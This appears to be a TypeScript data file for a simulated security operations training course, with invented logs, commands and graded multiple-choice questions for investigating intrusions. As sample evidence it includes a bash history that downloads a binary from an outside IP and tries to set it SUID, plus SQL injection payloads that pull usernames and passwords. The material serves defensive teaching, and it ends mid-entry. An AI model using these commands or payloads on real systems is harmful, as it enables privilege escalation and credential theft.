// AstraNova SOC Interactive Investigation Data
// Rich log samples, decision points, and terminal commands for each SOC module scenario

export interface LogEntry {
  timestamp: string;
  source: string;
  severity: 'info' | 'warning' | 'error' | 'critical';
  message: string;
  raw: string;
}

export interface DecisionPoint {
  question: string;
  options: { label: string; correct: boolean; feedback: string }[];
}

export interface InteractiveStep {
  title: string;
  description: string;
  tool: string; // which SOC tool to use
  logs: LogEntry[];
  terminalCommands?: { command: string; output: string }[];
  decision?: DecisionPoint;
  hint?: string;
  skillTag: string;
}

export interface InteractiveScenario {
  moduleId: number;
  alertTimestamp: string;
  alertId: string;
  steps: InteractiveStep[];
  summary: { finding: string; classification: 'true_positive' | 'false_positive' | 'benign'; recommendation: string };
}

export const interactiveScenarios: InteractiveScenario[] = [
  {
    moduleId: 1,
    alertTimestamp: '2026-03-06T02:14:33Z',
    alertId: 'AN-SOC-2026-0001',
    summary: { finding: 'Unregistered IoT device connected to corporate VLAN without EDR agent', classification: 'true_positive', recommendation: 'Isolate device, register in CMDB, install EDR agent before reconnection' },
    steps: [
      {
        title: 'Review DHCP Lease Logs',
        description: 'An unknown MAC address appeared on VLAN 50. Check DHCP logs to identify when the device connected and what IP it received.',
        tool: 'SIEM',
        skillTag: 'Log Reading',
        logs: [
          { timestamp: '2026-03-06T02:14:33Z', source: 'dhcp-server', severity: 'info', message: 'DHCPDISCOVER from 00:1A:2B:3C:4D:5E via eth0', raw: 'Mar  6 02:14:33 dhcp-srv dhcpd[1842]: DHCPDISCOVER from 00:1a:2b:3c:4d:5e via eth0' },
          { timestamp: '2026-03-06T02:14:33Z', source: 'dhcp-server', severity: 'info', message: 'DHCPOFFER on 10.10.50.217 to 00:1A:2B:3C:4D:5E', raw: 'Mar  6 02:14:33 dhcp-srv dhcpd[1842]: DHCPOFFER on 10.10.50.217 to 00:1a:2b:3c:4d:5e via eth0' },
          { timestamp: '2026-03-06T02:14:34Z', source: 'dhcp-server', severity: 'info', message: 'DHCPACK on 10.10.50.217 to 00:1A:2B:3C:4D:5E (unknown)', raw: 'Mar  6 02:14:34 dhcp-srv dhcpd[1842]: DHCPACK on 10.10.50.217 to 00:1a:2b:3c:4d:5e (unknown) via eth0' },
        ],
        terminalCommands: [
          { command: 'grep "00:1a:2b:3c:4d:5e" /var/log/dhcpd.log', output: 'Mar  6 02:14:33 dhcp-srv dhcpd[1842]: DHCPDISCOVER from 00:1a:2b:3c:4d:5e via eth0\nMar  6 02:14:33 dhcp-srv dhcpd[1842]: DHCPOFFER on 10.10.50.217 to 00:1a:2b:3c:4d:5e via eth0\nMar  6 02:14:34 dhcp-srv dhcpd[1842]: DHCPACK on 10.10.50.217 to 00:1a:2b:3c:4d:5e (unknown) via eth0' },
          { command: 'arp -a | grep 10.10.50.217', output: '? (10.10.50.217) at 00:1a:2b:3c:4d:5e [ether] on eth0' },
        ],
        decision: {
          question: 'What does the hostname "(unknown)" in the DHCP log indicate?',
          options: [
            { label: 'The device did not send a hostname during DHCP request — it is unregistered', correct: true, feedback: 'Correct. Corporate devices always send hostnames via DHCP option 12. An unknown hostname suggests a rogue or unmanaged device.' },
            { label: 'The DHCP server is misconfigured', correct: false, feedback: 'Unlikely. Other devices on the same VLAN are resolving with proper hostnames.' },
            { label: 'This is normal for guest devices', correct: false, feedback: 'Guest devices should be on a separate VLAN (e.g., VLAN 99), not VLAN 50 (corporate endpoints).' },
          ],
        },
        hint: 'Look at the hostname field in the DHCPACK line. What does "(unknown)" tell you about this device?',
      },
      {
        title: 'Check Active Directory Registration',
        description: 'Query AD to determine if this device is domain-joined and has a registered computer account.',
        tool: 'Active Directory',
        skillTag: 'Asset Verification',
        logs: [
          { timestamp: '2026-03-06T02:20:00Z', source: 'ad-query', severity: 'warning', message: 'No computer object found for MAC 00:1A:2B:3C:4D:5E or IP 10.10.50.217', raw: 'PS> Get-ADComputer -Filter {IPv4Address -eq "10.10.50.217"}\nWARNING: No matching computer objects found.' },
        ],
        terminalCommands: [
          { command: 'Get-ADComputer -Filter {IPv4Address -eq "10.10.50.217"}', output: 'WARNING: No matching computer objects found.' },
          { command: 'nslookup 10.10.50.217', output: '*** Can\'t find 10.10.50.217: Non-existent domain' },
        ],
        decision: {
          question: 'The device is not in Active Directory. What should you conclude?',
          options: [
            { label: 'The device is not domain-joined — it is unmanaged and potentially rogue', correct: true, feedback: 'Correct. All corporate endpoints must be domain-joined. An unregistered device on a corporate VLAN is a policy violation and security risk.' },
            { label: 'AD sync is delayed, check again tomorrow', correct: false, feedback: 'AD sync is near-instant for domain-joined devices. A missing entry means it was never joined.' },
            { label: 'Personal device — acceptable under BYOD policy', correct: false, feedback: 'BYOD devices must be on a separate VLAN with NAC enforcement, not on VLAN 50.' },
          ],
        },
      },
      {
        title: 'Verify EDR Agent Status',
        description: 'Check the EDR console for any agent enrollment from this IP or MAC address.',
        tool: 'EDR Console',
        skillTag: 'Endpoint Visibility',
        logs: [
          { timestamp: '2026-03-06T02:25:00Z', source: 'edr-console', severity: 'warning', message: 'No agent registered for IP 10.10.50.217. Device is unprotected.', raw: '[EDR] Agent lookup: IP=10.10.50.217 MAC=00:1a:2b:3c:4d:5e — STATUS: NOT_ENROLLED' },
        ],
        decision: {
          question: 'An endpoint without an EDR agent on the corporate network is:',
          options: [
            { label: 'A security blind spot — no visibility into processes, files, or network activity', correct: true, feedback: 'Correct. Without an EDR agent, the SOC cannot detect malware, lateral movement, or data exfiltration on this endpoint.' },
            { label: 'Acceptable if it has antivirus installed', correct: false, feedback: 'Traditional AV is not a substitute for EDR. The SOC requires process-level telemetry for detection.' },
            { label: 'Not a concern if the firewall is active', correct: false, feedback: 'The firewall operates at the network perimeter. An internal unmonitored device bypasses perimeter controls.' },
          ],
        },
      },
      {
        title: 'Classify Risk & Recommend Action',
        description: 'Based on your investigation, classify this asset and determine the appropriate response.',
        tool: 'Ticketing System',
        skillTag: 'Risk Classification',
        logs: [],
        decision: {
          question: 'What is the correct L1 action for this unregistered, unprotected device?',
          options: [
            { label: 'Isolate at switch port, create incident ticket, notify IT asset management', correct: true, feedback: 'Correct. The L1 analyst should contain the risk (port disable), document the finding, and escalate to the appropriate team.' },
            { label: 'Ignore — it may be a temporary test device', correct: false, feedback: 'Never assume. Unknown devices on corporate VLANs must be investigated and documented.' },
            { label: 'Wipe the device remotely', correct: false, feedback: 'L1 analysts do not have authority to perform remote wipes. This requires L2/IR approval and is disproportionate for an unregistered device.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 2,
    alertTimestamp: '2026-03-06T02:00:12Z',
    alertId: 'AN-SOC-2026-0002',
    summary: { finding: 'Scheduled maintenance script executed PowerShell at 02:00 AM — false positive after verification', classification: 'false_positive', recommendation: 'Whitelist the scheduled task hash, add baseline exception for weekly maintenance window' },
    steps: [
      {
        title: 'Inspect EDR Process Tree',
        description: 'A PowerShell process was detected on WIN-FS01 (file server) at 02:00 AM. Review the process hierarchy.',
        tool: 'EDR Console',
        skillTag: 'Process Analysis',
        logs: [
          { timestamp: '2026-03-06T02:00:12Z', source: 'edr', severity: 'warning', message: 'powershell.exe spawned by services.exe on WIN-FS01', raw: '[EDR] Process: powershell.exe PID:4892 PPID:684 User:SYSTEM Path:C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe CMD: -ExecutionPolicy Bypass -File C:\\Maintenance\\weekly-cleanup.ps1' },
          { timestamp: '2026-03-06T02:00:12Z', source: 'edr', severity: 'info', message: 'Parent process: services.exe (PID 684) — Windows Service Control Manager', raw: '[EDR] Process: services.exe PID:684 PPID:4 User:SYSTEM Path:C:\\Windows\\System32\\services.exe' },
        ],
        terminalCommands: [
          { command: 'Get-Process -Id 4892 | Select-Object ProcessName,Path,StartTime', output: 'ProcessName  Path                                                     StartTime\n-----------  ----                                                     ---------\npowershell   C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe  3/6/2026 2:00:12 AM' },
          { command: 'Get-ScheduledTask | Where-Object {$_.TaskName -like "*cleanup*"}', output: 'TaskName                     State    TaskPath\n--------                     -----    --------\nWeekly-Disk-Cleanup          Ready    \\Maintenance\\' },
        ],
        decision: {
          question: 'PowerShell was spawned by services.exe. What does this parent-child relationship indicate?',
          options: [
            { label: 'It was launched via a Windows scheduled task or service — potentially legitimate', correct: true, feedback: 'Correct. services.exe is the Windows Service Control Manager. When it spawns PowerShell, it usually indicates a scheduled task or Windows service execution.' },
            { label: 'It is definitely malicious — PowerShell should never run on servers', correct: false, feedback: 'PowerShell is a legitimate administration tool. The key is determining WHO launched it and WHY, not just that it ran.' },
            { label: 'services.exe is compromised', correct: false, feedback: 'services.exe is a protected system process. Its compromise would indicate a rootkit, which would show other indicators.' },
          ],
        },
      },
      {
        title: 'Verify Against Baseline',
        description: 'Check if this PowerShell execution matches the approved maintenance schedule and script hash.',
        tool: 'CMDB / Baseline',
        skillTag: 'Baseline Comparison',
        logs: [
          { timestamp: '2026-03-06T02:00:12Z', source: 'cmdb', severity: 'info', message: 'WIN-FS01 maintenance window: Every Saturday 02:00-04:00 UTC', raw: '[CMDB] Asset: WIN-FS01 | Maintenance: SAT 02:00-04:00 UTC | Owner: IT Operations | Script: weekly-cleanup.ps1 | Hash: a3f2c8e1...' },
        ],
        terminalCommands: [
          { command: 'Get-FileHash C:\\Maintenance\\weekly-cleanup.ps1', output: 'Algorithm  Hash\n---------  ----\nSHA256     a3f2c8e1b9d4f6a7c2e8d1b5f3a9c7e2d4b6f8a1c3e5d7b9f2a4c6e8d1b3f5a7' },
        ],
        decision: {
          question: 'The script hash matches the approved baseline and it ran during the maintenance window. Your classification?',
          options: [
            { label: 'False Positive — legitimate scheduled maintenance', correct: true, feedback: 'Correct. The execution time, parent process, script path, and hash all match the approved baseline. Document as FP and consider adding a whitelist rule.' },
            { label: 'True Positive — all PowerShell on servers is suspicious', correct: false, feedback: 'Not all PowerShell is malicious. Context matters: who, what, when, where, and why.' },
            { label: 'Needs more investigation — check for 30 more days', correct: false, feedback: 'Excessive investigation of verified benign activity wastes SOC resources and increases alert fatigue.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 3,
    alertTimestamp: '2026-03-06T08:22:15Z',
    alertId: 'AN-SOC-2026-0003',
    summary: { finding: 'DNS tunneling C2 channel detected from endpoint WS-FIN-042', classification: 'true_positive', recommendation: 'Isolate endpoint, block DNS domain at firewall, escalate to IR team for forensic analysis' },
    steps: [
      {
        title: 'Analyze DNS Query Patterns',
        description: 'Endpoint WS-FIN-042 is generating thousands of DNS queries. Examine the query patterns for anomalies.',
        tool: 'DNS Logs',
        skillTag: 'Traffic Analysis',
        logs: [
          { timestamp: '2026-03-06T08:22:15Z', source: 'dns-server', severity: 'warning', message: 'High-volume DNS queries from 10.10.50.42 to x7k2m.data-sync-cdn.xyz', raw: '08:22:15 query: x7k2m.data-sync-cdn.xyz A IN 10.10.50.42' },
          { timestamp: '2026-03-06T08:22:45Z', source: 'dns-server', severity: 'warning', message: 'DNS query from 10.10.50.42 to p9f3r.data-sync-cdn.xyz', raw: '08:22:45 query: p9f3r.data-sync-cdn.xyz A IN 10.10.50.42' },
          { timestamp: '2026-03-06T08:23:15Z', source: 'dns-server', severity: 'warning', message: 'DNS query from 10.10.50.42 to q1w8t.data-sync-cdn.xyz', raw: '08:23:15 query: q1w8t.data-sync-cdn.xyz A IN 10.10.50.42' },
          { timestamp: '2026-03-06T08:23:45Z', source: 'dns-server', severity: 'warning', message: 'DNS query from 10.10.50.42 to m4k7p.data-sync-cdn.xyz', raw: '08:23:45 query: m4k7p.data-sync-cdn.xyz A IN 10.10.50.42' },
        ],
        terminalCommands: [
          { command: 'cat /var/log/dns/query.log | grep "10.10.50.42" | wc -l', output: '10,247 queries in last 60 minutes' },
          { command: 'cat /var/log/dns/query.log | grep "10.10.50.42" | awk \'{print $3}\' | sort -u | head -5', output: 'x7k2m.data-sync-cdn.xyz\np9f3r.data-sync-cdn.xyz\nq1w8t.data-sync-cdn.xyz\nm4k7p.data-sync-cdn.xyz\nj2r9f.data-sync-cdn.xyz' },
        ],
        decision: {
          question: 'What makes these DNS queries suspicious?',
          options: [
            { label: 'Randomized subdomains at fixed intervals to the same domain — classic DNS tunneling/beaconing pattern', correct: true, feedback: 'Correct. The combination of randomized subdomains, consistent 30-second intervals, and high volume is a textbook DNS C2 beaconing pattern.' },
            { label: 'Too many DNS queries — the server is overloaded', correct: false, feedback: 'While the volume is high, the real indicator is the PATTERN: randomized subdomains and fixed timing, not just volume.' },
            { label: 'The domain looks like a CDN — probably legitimate', correct: false, feedback: 'Attackers deliberately use names like "data-sync-cdn" to appear legitimate. Always check domain registration date and reputation.' },
          ],
        },
        hint: 'Look at the subdomain pattern and the timing between queries. What is consistent?',
      },
      {
        title: 'Check Domain Reputation',
        description: 'Investigate the domain data-sync-cdn.xyz using threat intelligence.',
        tool: 'Threat Intel',
        skillTag: 'IOC Analysis',
        logs: [
          { timestamp: '2026-03-06T08:30:00Z', source: 'threat-intel', severity: 'critical', message: 'Domain data-sync-cdn.xyz registered 3 days ago. No legitimate business association. TLD .xyz flagged.', raw: '[TI] Domain: data-sync-cdn.xyz | Registered: 2026-03-03 | Registrar: NameCheap | Category: UNCATEGORIZED | Reputation: SUSPICIOUS | Age: 3 days' },
        ],
        terminalCommands: [
          { command: 'whois data-sync-cdn.xyz | grep -i "creation"', output: 'Creation Date: 2026-03-03T14:22:11Z' },
          { command: 'dig data-sync-cdn.xyz +short', output: '45.77.123.89' },
        ],
        decision: {
          question: 'The domain was registered 3 days ago with no business association. Combined with the query pattern, what is your assessment?',
          options: [
            { label: 'High-confidence malicious C2 domain — newly registered, randomized subdomains, beaconing behavior', correct: true, feedback: 'Correct. Newly registered domains with randomized subdomain patterns and regular beaconing are strong indicators of command-and-control infrastructure.' },
            { label: 'Could be a new legitimate service — wait for more data', correct: false, feedback: 'The combination of indicators (new domain + beaconing + randomized subdomains) provides sufficient confidence for immediate action. Waiting risks data loss.' },
          ],
        },
      },
      {
        title: 'Identify Endpoint Process',
        description: 'Check what process on WS-FIN-042 is generating these DNS requests.',
        tool: 'EDR Console',
        skillTag: 'Process Investigation',
        logs: [
          { timestamp: '2026-03-06T08:35:00Z', source: 'edr', severity: 'critical', message: 'svchost.exe (PID 3128) making DNS queries to data-sync-cdn.xyz — injected thread detected', raw: '[EDR] WS-FIN-042 | PID:3128 svchost.exe | Thread injection detected | DNS: data-sync-cdn.xyz | Network: 45.77.123.89:443' },
        ],
        terminalCommands: [
          { command: 'Get-Process -Id 3128 | Select ProcessName,Path', output: 'ProcessName  Path\n-----------  ----\nsvchost      C:\\Windows\\System32\\svchost.exe' },
        ],
        decision: {
          question: 'svchost.exe with an injected thread is making C2 calls. What is the immediate L1 action?',
          options: [
            { label: 'Isolate the endpoint via EDR, block the domain at firewall, escalate to L2/IR', correct: true, feedback: 'Correct. Active C2 communication requires immediate containment. Network isolation prevents data exfiltration while preserving forensic evidence.' },
            { label: 'Kill the process and monitor', correct: false, feedback: 'Killing the process destroys forensic evidence and the malware may have persistence mechanisms to restart.' },
            { label: 'Reimage the machine immediately', correct: false, feedback: 'Reimaging destroys evidence. Forensic analysis must be completed first to understand the full scope of compromise.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 4,
    alertTimestamp: '2026-03-06T03:47:22Z',
    alertId: 'AN-SOC-2026-0004',
    summary: { finding: 'Privilege escalation attempt via SUID binary on production Linux server', classification: 'true_positive', recommendation: 'Lock user account, remove SUID binary, escalate for full server audit' },
    steps: [
      {
        title: 'Review Auditd Alert',
        description: 'Auditd triggered on LIN-PROD-03. A user attempted to set the SUID bit on a binary in /tmp.',
        tool: 'SIEM',
        skillTag: 'Linux Security',
        logs: [
          { timestamp: '2026-03-06T03:47:22Z', source: 'auditd', severity: 'critical', message: 'SYSCALL: chmod +s /tmp/exploit — user jthompson (uid=1042)', raw: 'type=SYSCALL msg=audit(1709690842.112:4521): arch=c000003e syscall=90 success=no exit=-1 a0=7ffd2c a1=4755 uid=1042 gid=1042 comm="chmod" exe="/usr/bin/chmod" key="suid_changes"' },
          { timestamp: '2026-03-06T03:47:22Z', source: 'auditd', severity: 'critical', message: 'PATH: /tmp/exploit — inode 2841923', raw: 'type=PATH msg=audit(1709690842.112:4521): item=0 name="/tmp/exploit" inode=2841923 dev=fd:01 mode=0100755 ouid=1042 ogid=1042' },
        ],
        terminalCommands: [
          { command: 'ausearch -k suid_changes --start recent', output: 'type=SYSCALL ... uid=1042 comm="chmod" exe="/usr/bin/chmod" key="suid_changes"\ntype=PATH ... name="/tmp/exploit" mode=0100755' },
          { command: 'id jthompson', output: 'uid=1042(jthompson) gid=1042(jthompson) groups=1042(jthompson),100(developers)' },
        ],
        decision: {
          question: 'What makes setting SUID on /tmp/exploit a critical security concern?',
          options: [
            { label: 'SUID allows any user to execute the binary with the file owner\'s privileges — /tmp is writable by anyone', correct: true, feedback: 'Correct. SUID binaries in /tmp are a classic privilege escalation technique. If successful, any user could execute it with elevated privileges.' },
            { label: 'It is just a chmod command — developers do this regularly', correct: false, feedback: 'Setting SUID bit is not routine. It is specifically monitored by auditd because it is a privilege escalation vector.' },
          ],
        },
      },
      {
        title: 'Check User Session History',
        description: 'Investigate what user jthompson was doing before and after the SUID attempt.',
        tool: 'SSH Logs',
        skillTag: 'Session Analysis',
        logs: [
          { timestamp: '2026-03-06T03:40:11Z', source: 'ssh', severity: 'info', message: 'jthompson logged in from 10.10.50.88 via SSH', raw: 'Mar  6 03:40:11 lin-prod-03 sshd[8821]: Accepted publickey for jthompson from 10.10.50.88 port 52341' },
          { timestamp: '2026-03-06T03:42:55Z', source: 'bash-history', severity: 'warning', message: 'wget http://45.77.88.99/exploit -O /tmp/exploit', raw: '2026-03-06T03:42:55 jthompson: wget http://45.77.88.99/exploit -O /tmp/exploit' },
          { timestamp: '2026-03-06T03:43:12Z', source: 'bash-history', severity: 'warning', message: 'chmod +x /tmp/exploit', raw: '2026-03-06T03:43:12 jthompson: chmod +x /tmp/exploit' },
          { timestamp: '2026-03-06T03:47:22Z', source: 'bash-history', severity: 'critical', message: 'chmod +s /tmp/exploit (FAILED — permission denied)', raw: '2026-03-06T03:47:22 jthompson: chmod +s /tmp/exploit' },
        ],
        terminalCommands: [
          { command: 'last jthompson | head -3', output: 'jthompson pts/2  10.10.50.88  Sat Mar  6 03:40   still logged in' },
          { command: 'cat /home/jthompson/.bash_history | tail -5', output: 'wget http://45.77.88.99/exploit -O /tmp/exploit\nchmod +x /tmp/exploit\nchmod +s /tmp/exploit\nls -la /tmp/exploit\nwhoami' },
        ],
        decision: {
          question: 'The user downloaded a binary from an external IP and tried to set SUID. What is this?',
          options: [
            { label: 'Deliberate privilege escalation attempt — user downloaded an exploit tool from an external server', correct: true, feedback: 'Correct. The sequence wget→chmod+x→chmod+s is a textbook privilege escalation chain. The external IP hosting the binary is a strong IOC.' },
            { label: 'Developer testing — they might be debugging', correct: false, feedback: 'Developers should never download binaries from external IPs to production servers or attempt SUID modifications.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 5,
    alertTimestamp: '2026-03-06T09:15:33Z',
    alertId: 'AN-SOC-2026-0005',
    summary: { finding: 'Spearphishing campaign targeting Finance department with macro-enabled Excel attachments', classification: 'true_positive', recommendation: 'Quarantine all emails, block sender domain, scan all recipient endpoints, reset credentials for users who opened attachments' },
    steps: [
      {
        title: 'Analyze Email Headers',
        description: 'The email gateway flagged multiple emails with .xlsm attachments. Examine the email headers for spoofing indicators.',
        tool: 'Email Gateway',
        skillTag: 'Email Analysis',
        logs: [
          { timestamp: '2026-03-06T09:15:33Z', source: 'email-gw', severity: 'warning', message: 'Suspicious email: From: accounting@vendorsync-global.com To: finance-team@astranova.com', raw: 'From: accounting@vendorsync-global.com\nReturn-Path: bounce@mail.suspicious-relay.ru\nReceived: from mail.suspicious-relay.ru (45.155.204.77)\nSubject: Q4 Invoice Reconciliation - URGENT\nAttachment: Q4_Reconciliation_Final.xlsm (148KB)' },
          { timestamp: '2026-03-06T09:15:33Z', source: 'email-gw', severity: 'warning', message: 'SPF: FAIL — sender IP 45.155.204.77 not authorized for vendorsync-global.com', raw: 'Authentication-Results: spf=fail (sender IP 45.155.204.77); dkim=none; dmarc=fail action=quarantine' },
        ],
        terminalCommands: [
          { command: 'grep "vendorsync-global.com" /var/log/mail/gateway.log | wc -l', output: '14 emails from this domain in the last hour' },
          { command: 'whois vendorsync-global.com | grep "Creation"', output: 'Creation Date: 2026-03-04T08:11:22Z  (registered 2 days ago)' },
        ],
        decision: {
          question: 'The Return-Path differs from the From address, SPF fails, and the domain was registered 2 days ago. What does this tell you?',
          options: [
            { label: 'The email is spoofed — the sender domain is fake and the email originates from a suspicious relay server', correct: true, feedback: 'Correct. Return-Path mismatch + SPF fail + newly registered domain = classic email spoofing. The .xlsm attachment likely contains malicious macros.' },
            { label: 'SPF failures happen sometimes — it could be a legitimate vendor', correct: false, feedback: 'SPF failures combined with a 2-day-old domain and Return-Path mismatch are definitive spoofing indicators, not configuration issues.' },
          ],
        },
      },
      {
        title: 'Check Attachment Threat Intel',
        description: 'Analyze the .xlsm file hash against threat intelligence databases.',
        tool: 'Threat Intel',
        skillTag: 'IOC Correlation',
        logs: [
          { timestamp: '2026-03-06T09:20:00Z', source: 'threat-intel', severity: 'critical', message: 'File hash matches known Emotet dropper variant — 47/72 AV detections', raw: '[TI] SHA256: e8b2c4d6f1a3b5c7d9e1f2a4b6c8d0e2f4a6b8c0d2e4f6a8b0c2d4e6f8a0b2c4\nVirusTotal: 47/72 detections\nClassification: Trojan.Emotet.Dropper\nFirst seen: 2026-03-05' },
        ],
        decision: {
          question: '47 out of 72 antivirus engines detect this file as malicious. What is the priority action?',
          options: [
            { label: 'Quarantine all 14 emails immediately, identify which recipients opened the attachment', correct: true, feedback: 'Correct. With confirmed malware, immediate quarantine prevents further exposure. Identifying who opened attachments is critical for containment.' },
            { label: 'Wait for the sandbox analysis to complete', correct: false, feedback: '47/72 detections is conclusive. Waiting for sandbox results when threat intel is clear delays containment.' },
          ],
        },
      },
      {
        title: 'Identify Affected Users',
        description: 'Determine which employees opened the attachment and may be compromised.',
        tool: 'EDR Console',
        skillTag: 'Scope Assessment',
        logs: [
          { timestamp: '2026-03-06T09:25:00Z', source: 'edr', severity: 'critical', message: '3 of 14 recipients opened the attachment. 2 endpoints show macro execution.', raw: '[EDR] Macro execution detected:\n  WS-FIN-018 (r.patel@astranova.com) — EXCEL.EXE → cmd.exe → powershell.exe\n  WS-FIN-023 (s.kumar@astranova.com) — EXCEL.EXE → cmd.exe → certutil.exe' },
          { timestamp: '2026-03-06T09:25:00Z', source: 'edr', severity: 'info', message: 'WS-FIN-031 (m.chen@astranova.com) opened but macros were blocked by policy', raw: '[EDR] WS-FIN-031: EXCEL.EXE opened Q4_Reconciliation_Final.xlsm — macros BLOCKED by GPO' },
        ],
        decision: {
          question: 'Two endpoints show EXCEL.EXE spawning cmd.exe/powershell.exe after opening the attachment. What does this process chain indicate?',
          options: [
            { label: 'Malicious macro executed successfully — these endpoints are compromised and need immediate isolation', correct: true, feedback: 'Correct. EXCEL.EXE → cmd.exe → powershell.exe is the signature of a macro-based attack. These endpoints must be isolated immediately.' },
            { label: 'Excel macros are normal business tools — this is expected behavior', correct: false, feedback: 'Legitimate macros do not spawn cmd.exe or powershell.exe. This process chain is a definitive compromise indicator.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 6,
    alertTimestamp: '2026-03-06T14:30:00Z',
    alertId: 'AN-SOC-2026-0006',
    summary: { finding: 'Firewall log ingestion stopped for 45 minutes due to syslog collector service crash', classification: 'true_positive', recommendation: 'Restore log collection, investigate gap period, document as visibility incident' },
    steps: [
      {
        title: 'Check SIEM Connector Health',
        description: 'The SIEM shows zero firewall events for 45 minutes. Investigate the ingestion pipeline.',
        tool: 'SIEM Health',
        skillTag: 'Tool Monitoring',
        logs: [
          { timestamp: '2026-03-06T14:30:00Z', source: 'siem-health', severity: 'critical', message: 'Data source FW-01 — last event received: 13:45:00 UTC. Gap: 45 minutes.', raw: '[SIEM-HEALTH] Connector: FW-01-Syslog | Status: STALE | Last Event: 2026-03-06T13:45:00Z | Expected Rate: 500 EPS | Current: 0 EPS' },
        ],
        decision: {
          question: 'A 45-minute gap in firewall logs is a security concern because:',
          options: [
            { label: 'Any attacks during this window would be invisible to the SOC — it is a detection blind spot', correct: true, feedback: 'Correct. Log gaps mean the SOC cannot detect, investigate, or respond to any threats that occurred during that window.' },
            { label: 'It is just a data quality issue — not a security concern', correct: false, feedback: 'Log gaps are critical security events. Attackers deliberately target logging infrastructure to create blind spots.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 7,
    alertTimestamp: '2026-03-06T04:12:45Z',
    alertId: 'AN-SOC-2026-0007',
    summary: { finding: 'Brute force attack against service account from external IP — no successful logins', classification: 'true_positive', recommendation: 'Block source IP at firewall, verify account lockout, review service account exposure' },
    steps: [
      {
        title: 'Correlate Failed Login Events',
        description: '500+ failed login attempts in 10 minutes against svc-exchange from external IP 185.220.101.44.',
        tool: 'SIEM',
        skillTag: 'Log Correlation',
        logs: [
          { timestamp: '2026-03-06T04:12:45Z', source: 'ad-auth', severity: 'warning', message: 'Failed logon: svc-exchange from 185.220.101.44 — Event ID 4625', raw: 'EventID: 4625 | Account: svc-exchange | Source: 185.220.101.44 | Failure Reason: Bad Password | Logon Type: 10' },
          { timestamp: '2026-03-06T04:12:46Z', source: 'ad-auth', severity: 'warning', message: 'Failed logon: svc-exchange from 185.220.101.44 — Event ID 4625', raw: 'EventID: 4625 | Account: svc-exchange | Source: 185.220.101.44 | Failure Reason: Bad Password | Logon Type: 10' },
          { timestamp: '2026-03-06T04:12:47Z', source: 'ad-auth', severity: 'warning', message: 'Failed logon: svc-exchange from 185.220.101.44 — Event ID 4625', raw: 'EventID: 4625 | Account: svc-exchange | Source: 185.220.101.44 | Failure Reason: Bad Password | Logon Type: 10' },
          { timestamp: '2026-03-06T04:22:30Z', source: 'ad-auth', severity: 'info', message: 'Account svc-exchange locked out after 512 failed attempts', raw: 'EventID: 4740 | Account: svc-exchange | Caller: DC01 | Lock Reason: Bad Password Threshold Exceeded' },
        ],
        terminalCommands: [
          { command: 'grep "4625" /var/log/auth/ad-events.log | grep "185.220.101.44" | wc -l', output: '512' },
          { command: 'whois 185.220.101.44 | grep -i "country\\|org"', output: 'country:  DE\norg:      Tor Exit Node (AS24482)' },
        ],
        decision: {
          question: 'The source IP is a known Tor exit node. What does this mean for attribution?',
          options: [
            { label: 'The attacker is using Tor to anonymize their origin — direct attribution is not possible, focus on blocking and defense', correct: true, feedback: 'Correct. Tor exit nodes anonymize traffic. Focus on blocking the IP, verifying no successful logins, and hardening the exposed service.' },
            { label: 'Germany-based attacker — report to German authorities', correct: false, feedback: 'The IP is a Tor exit node, not the attacker\'s real location. Tor routes traffic through multiple countries.' },
          ],
        },
      },
      {
        title: 'Verify No Successful Logins',
        description: 'Critical check: Did any login succeed before the account locked out?',
        tool: 'AD Auth Logs',
        skillTag: 'Evidence Verification',
        logs: [
          { timestamp: '2026-03-06T04:25:00Z', source: 'ad-auth', severity: 'info', message: 'Search for Event ID 4624 (successful logon) for svc-exchange from 185.220.101.44: 0 results', raw: 'Search: EventID=4624 AND Account=svc-exchange AND SourceIP=185.220.101.44 | Results: 0' },
        ],
        terminalCommands: [
          { command: 'grep "4624" /var/log/auth/ad-events.log | grep "svc-exchange" | grep "185.220.101.44"', output: '(no results)' },
        ],
        decision: {
          question: 'No successful logins from the attacker IP. The account is locked. What are your next actions?',
          options: [
            { label: 'Block the Tor exit IP at firewall, verify service account is not exposed to the internet, document incident', correct: true, feedback: 'Correct. Block the IP, investigate why a service account was reachable from the internet (this is a configuration issue), and document for the shift report.' },
            { label: 'Close the alert — the attack failed', correct: false, feedback: 'While the brute force failed, the fact that a service account was reachable from the internet is a vulnerability that needs remediation.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 8,
    alertTimestamp: '2026-03-06T11:33:18Z',
    alertId: 'AN-SOC-2026-0008',
    summary: { finding: 'SQL injection attack against /api/users — some queries reached the database', classification: 'true_positive', recommendation: 'Block attacker IP, patch application, audit database for data exfiltration' },
    steps: [
      {
        title: 'Review WAF Alert Details',
        description: 'The WAF flagged SQL injection patterns in HTTP requests to the /api/users endpoint.',
        tool: 'WAF Logs',
        skillTag: 'Web Attack Analysis',
        logs: [
          { timestamp: '2026-03-06T11:33:18Z', source: 'waf', severity: 'critical', message: 'SQL Injection detected: GET /api/users?id=1\' OR 1=1--', raw: '[WAF] Rule: 942100 | Action: DETECT | Client: 91.234.56.78 | Request: GET /api/users?id=1%27%20OR%201%3D1-- | Status: 200 | Matched: SQL Injection' },
          { timestamp: '2026-03-06T11:33:22Z', source: 'waf', severity: 'critical', message: 'SQL Injection detected: GET /api/users?id=1\' UNION SELECT username,password FROM users--', raw: '[WAF] Rule: 942180 | Action: DETECT | Client: 91.234.56.78 | Request: GET /api/users?id=1%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users-- | Status: 200' },
        ],
        decision: {
          question: 'The WAF detected the attack but the HTTP status is 200 OK. What does this mean?',
          options: [
            { label: 'The WAF is in DETECT mode, not BLOCK mode — the malicious requests reached the application', correct: true, feedback: 'Correct. A 200 response means the application processed the request. The WAF detected but did not block it — a critical misconfiguration.' },
            { label: '200 OK means the WAF successfully blocked the attack', correct: false, feedback: '200 OK indicates the server processed the request successfully. A blocked request would show 403 Forbidden.' },
          ],
        },
      },
    ],
  },
  {
    moduleId: 9,
    alertTimestamp: '2026-03-06T06:45:00Z',
    alertId: 'AN-SOC-2026-0009',
